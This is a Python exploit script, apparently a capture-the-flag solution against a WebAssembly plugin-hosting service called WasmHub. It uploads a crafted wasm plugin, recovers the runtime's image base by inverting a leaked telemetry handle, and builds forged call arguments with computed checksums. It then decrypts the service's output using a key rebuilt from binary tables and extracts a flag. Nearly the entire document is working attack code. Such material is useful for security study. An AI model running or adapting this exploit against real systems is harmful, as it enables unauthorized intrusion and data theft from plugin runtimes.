#!/usr/bin/env python3
import base64
import json
import os
import re
import struct
import sys
import urllib.error
import urllib.request

BASE = (sys.argv[1] if len(sys.argv) > 1 else os.environ.get("TARGET", "")).rstrip("/")
if not BASE:
    print("usage: python exp.py http://<target>")
    sys.exit(1)

WASM_B64 = "AGFzbQEAAAABJwNgAX8BfmAAAX5gGn5+fn5+fn5+fn5+fn5+fn5+fn5+fn5+fn5+AAIWAQNlbnYOdGVsZW1ldHJ5X29wZW4AAAMDAgECBxYCCGFjdGl2YXRlAAEHcHJvY2VzcwACCgwCBgBBARAACwMAAQs="
WASM = base64.b64decode(WASM_B64)

# 固定密钥由 device-runtime 0xe2270、0xe2280、0xe22a0 三张 16 字节表推导
T_K = bytes.fromhex("57486d318f3a5c2136d14b97a5c39e71")
T_S = bytes.fromhex("66756e6374696f6e207369676e617475")
T_M = bytes.fromhex("6d616c666f726d65642066756e637469")

def rol8(x, n):
    n &= 7
    return ((x << n) | (x >> (8 - n))) & 0xff if n else x

KEY = bytes(rol8(T_M[i], (3 + 5 * i) & 7) ^ T_S[i] ^ T_K[i] for i in range(16))
MASK = 0xffffffff
C_CONST = [0x57484d31, 0x8f3a5c21, 0x36d14b97, 0xa5c39e71]

def rol32(x, n):
    n &= 31
    return ((x << n) | (x >> (32 - n))) & MASK if n else x & MASK

def ror32(x, n):
    n &= 31
    return ((x >> n) | (x << (32 - n))) & MASK if n else x & MASK

def block_encrypt(key16, block16):
    k = [int.from_bytes(key16[4*i:4*i+4], "big") for i in range(4)]
    X = int.from_bytes(block16[0:4], "big")
    Y = int.from_bytes(block16[4:8], "big")
    Z = int.from_bytes(block16[8:12], "big")
    W = int.from_bytes(block16[12:16], "big")

    s = (ror32(k[2], 11) ^ k[3] ^ k[0] ^ rol32(k[1], 7) ^ C_CONST[0]) & MASK
    rk = []
    for row in range(24):
        s ^= (s << 13) & MASK
        s ^= s >> 17
        s ^= (s << 5) & MASK
        s &= MASK
        base = ((row * 0x101019) + s) & MASK
        rot = (3 + 5 * row) & 31
        for di in range(4):
            idx = (row + di) & 3
            rk.append(rol32((k[idx] + C_CONST[idx] + base) & MASK, (rot + 7 * di) & 31))

    for row in range(24):
        rk0, rk1, rk2, rk3 = rk[row*4:row*4+4]
        A = (X + ((((ror32(Z, 7) + rol32(Y, 5)) & MASK) ^ rk0 ^ W)) + 0x9e3779b9) & MASK
        D = (Y + (rol32(X, 11) ^ Z ^ rk1) + 0x7f4a7c15) & MASK
        B = ((((X + W) & MASK) ^ rk3) + ror32(W, 9)) & MASK
        C = (ror32((((ror32(Y, 13) + W) & MASK) + rk2) & MASK, 15) ^ Z) & MASK
        X, Y, Z, W = C, B, A, D

    return b"".join(x.to_bytes(4, "big") for x in [
        X ^ rk[23*4 + 0],
        Y ^ rk[22*4 + 1],
        Z ^ rk[21*4 + 2],
        W ^ rk[20*4 + 3],
    ])

def fnv1a(data):
    h = 0x811c9dc5
    for b in data:
        h = ((h ^ b) * 0x01000193) & MASK
    return h

def decrypt_report(raw):
    length = struct.unpack(">I", raw[:4])[0]
    digest = struct.unpack(">I", raw[4:8])[0]
    iv = raw[8:24]
    ct = raw[24:24 + length]
    prev = iv
    pt = bytearray()
    for off in range(0, len(ct), 16):
        chunk = ct[off:off + 16]
        ks = block_encrypt(KEY, prev)
        pt += bytes(a ^ b for a, b in zip(chunk, ks))
        prev = chunk + b"\x00" * (16 - len(chunk))
    return bytes(pt), fnv1a(pt) == digest

def inv_xor_shift_right(y, shift, bits=64):
    x = y
    for _ in range(bits // shift + 1):
        x = y ^ (x >> shift)
    return x & ((1 << bits) - 1)

def handle_to_base(handle):
    return inv_xor_shift_right(handle ^ 0x9e3779b97f4a7c15, 17)

def mix_short(x):
    x = (x * 0xbf58476d1ce4e5b9) & 0xffffffffffffffff
    x ^= x >> 27
    x = (x * 0x94d049bb133111eb) & 0xffffffffffffffff
    x ^= x >> 31
    return x & 0xffffffffffffffff

def mix_full(x):
    x ^= x >> 30
    x = (x * 0xbf58476d1ce4e5b9) & 0xffffffffffffffff
    x ^= x >> 27
    x = (x * 0x94d049bb133111eb) & 0xffffffffffffffff
    x ^= x >> 31
    return x & 0xffffffffffffffff

def table_entry(i):
    f0 = mix_short(i ^ 0x6a09e6665b9b5096)
    f3 = mix_short(i ^ 0xa4093820b9bbd158)
    return f0, f3

def make_args(i, image_base):
    f0, f3 = table_entry(i)
    checksum = mix_full(f3 ^ f0 ^ image_base ^ 0x243f6a8885a308d3)
    args = [0] * 26
    args[20] = 0
    args[21] = 0x1041
    args[22] = 0x157484d48
    args[23] = f0
    args[24] = 0x140
    args[25] = checksum
    return args

def request(method, path, data=None, headers=None):
    req = urllib.request.Request(BASE + path, data=data, method=method, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=30) as resp:
            body = resp.read()
            return resp.status, json.loads(body.decode()) if body else {}
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")

def upload_plugin():
    boundary = "----WasmHubBoundary7MA4YWxkTrZu0gW"
    parts = []
    parts.append(("--%s\r\nContent-Disposition: form-data; name=\"name\"\r\n\r\nwasmhub-poc\r\n" % boundary).encode())
    parts.append(("--%s\r\nContent-Disposition: form-data; name=\"plugin\"; filename=\"plugin.wasm\"\r\nContent-Type: application/wasm\r\n\r\n" % boundary).encode() + WASM + b"\r\n")
    parts.append(("--%s--\r\n" % boundary).encode())
    status, result = request("POST", "/api/v1/plugins", b"".join(parts), {"Content-Type": "multipart/form-data; boundary=" + boundary})
    if status not in (200, 201) or not isinstance(result, dict) or not result.get("ok"):
        raise RuntimeError("upload failed: %s %r" % (status, result))
    return result["plugin"]["id"]

def activate(plugin_id):
    status, result = request("POST", "/api/v1/plugins/%s/activate" % plugin_id, b"{}", {"Content-Type": "application/json"})
    if status != 200 or not isinstance(result, dict) or not result.get("ok"):
        raise RuntimeError("activate failed: %s %r" % (status, result))
    session = result["session"]
    return session["id"], int(session["telemetry"]["handle"], 16)

def execute(session_id, args):
    payload = json.dumps({"arguments": args}).encode()
    return request("POST", "/api/v1/sessions/%s/execute" % session_id, payload, {"Content-Type": "application/json"})

def main():
    plugin_id = upload_plugin()
    print("[*] plugin", plugin_id)
    for attempt in range(1, 41):
        session_id, handle = activate(plugin_id)
        image_base = handle_to_base(handle)
        print("[*] session", attempt, session_id, "handle", hex(handle), "base", hex(image_base))
        for i in range(16):
            status, result = execute(session_id, make_args(i, image_base))
            if status != 200 or not isinstance(result, dict) or not result.get("ok"):
                print("[*] session ended at block", i, "status", status)
                break
            output = result["run"].get("output", "")
            try:
                raw = base64.b64decode(output)
                pt, ok = decrypt_report(raw)
            except Exception:
                continue
            m = re.search(rb"flag\{[^}\r\n]+\}", pt)
            if m:
                flag = m.group(0).decode()
                print("[+] block", i, "hash_ok", ok)
                print(flag)
                return
            if ok:
                print("[*] block", i, "random", pt[:8].hex())
        else:
            print("[*] all blocks read in this session")
    raise SystemExit("flag not found")

if __name__ == "__main__":
    main()
